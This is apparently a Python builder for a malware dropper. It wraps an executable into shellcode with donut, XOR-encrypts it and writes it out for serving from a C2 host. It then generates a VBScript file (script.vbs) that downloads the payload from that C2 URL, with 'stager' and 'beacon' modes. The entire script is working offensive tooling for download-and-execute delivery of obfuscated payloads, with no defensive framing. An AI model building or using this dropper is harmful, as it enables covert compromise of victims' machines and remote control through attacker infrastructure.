import argparse
import os
import subprocess
import sys
import tempfile

HERE = os.path.dirname(os.path.abspath(__file__))
sys.path.insert(0, HERE)
from crypt import xor_crypt as xor, XOR_KEY  # noqa: E402


def run(cmd):
    print("[*] " + " ".join(cmd))
    r = subprocess.run(cmd)
    if r.returncode != 0:
        raise SystemExit(f"command failed: {cmd[0]} (exit {r.returncode})")


def main():
    p = argparse.ArgumentParser(description="Build dropper (script.vbs)")
    p.add_argument("--mode", required=True, choices=["stager", "beacon"])
    p.add_argument("--payload", required=True,
                   help="exe (wrapped with donut) OR raw shellcode (with --shellcode)")
    p.add_argument("--shellcode", action="store_true",
                   help="payload is already raw shellcode; skip donut, just encrypt")
    p.add_argument("--host", required=True, help="C2 host for payload download")
    p.add_argument("--port", required=True, type=int, help="C2 port for payload download")
    p.add_argument("--dl-path", default="/payload.bin", help="path on C2 serving payload.bin")
    p.add_argument("--serve-dir", default="", help="dir to write encrypted payload.bin for serving")
    p.add_argument("--out", default="script.vbs")
    p.add_argument("--donut", default="donut")
    p.add_argument("--no-xor", action="store_true")
    a = p.parse_args()

    if not os.path.exists(a.payload):
        print("payload not found: " + a.payload, file=sys.stderr)
        return 1

    tmpdir = tempfile.mkdtemp(prefix="drp_")
    plain = os.path.join(tmpdir, "payload_plain.bin")

    if a.shellcode:
        with open(a.payload, "rb") as f:
            data = f.read()
        with open(plain, "wb") as f:
            f.write(data)
        print(f"[+] payload is raw shellcode: {len(data)} bytes (donut skipped)")
    else:
        run([a.donut, "-i", a.payload, "-a", "2", "-o", plain])
        with open(plain, "rb") as f:
            data = f.read()

    out_data = data if a.no_xor else xor(data, XOR_KEY)

    serve_dir = a.serve_dir or HERE
    os.makedirs(serve_dir, exist_ok=True)
    base = os.path.basename(a.dl_path) or "payload.bin"
    enc_path = os.path.join(serve_dir, base)
    src_abs = os.path.abspath(a.payload)
    if os.path.abspath(enc_path) == src_abs:
        enc_path = os.path.join(serve_dir, "payload_enc.bin")
        print("[!] serve path == source, writing to " + enc_path + " instead")
    with open(enc_path, "wb") as f:
        f.write(out_data)
    print(f"[+] encrypted payload: {enc_path} ({len(out_data)} bytes, xor={'off' if a.no_xor else 'on'})")

    dl_url = f"http://{a.host}:{a.port}{a.dl_path}"
    vbs = os.path.join(HERE, a.out)
    run([sys.executable, os.path.join(HERE, "build_vbs.py"),
         "--py", os.path.join(HERE, "payload.py"),
         "--url", dl_url,
         "--out", vbs])

    print()
    print(f"[+] {vbs}")
    print(f"    mode      : {a.mode}")
    print(f"    download  : {dl_url}")
    print(f"    serve file: {enc_path}")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
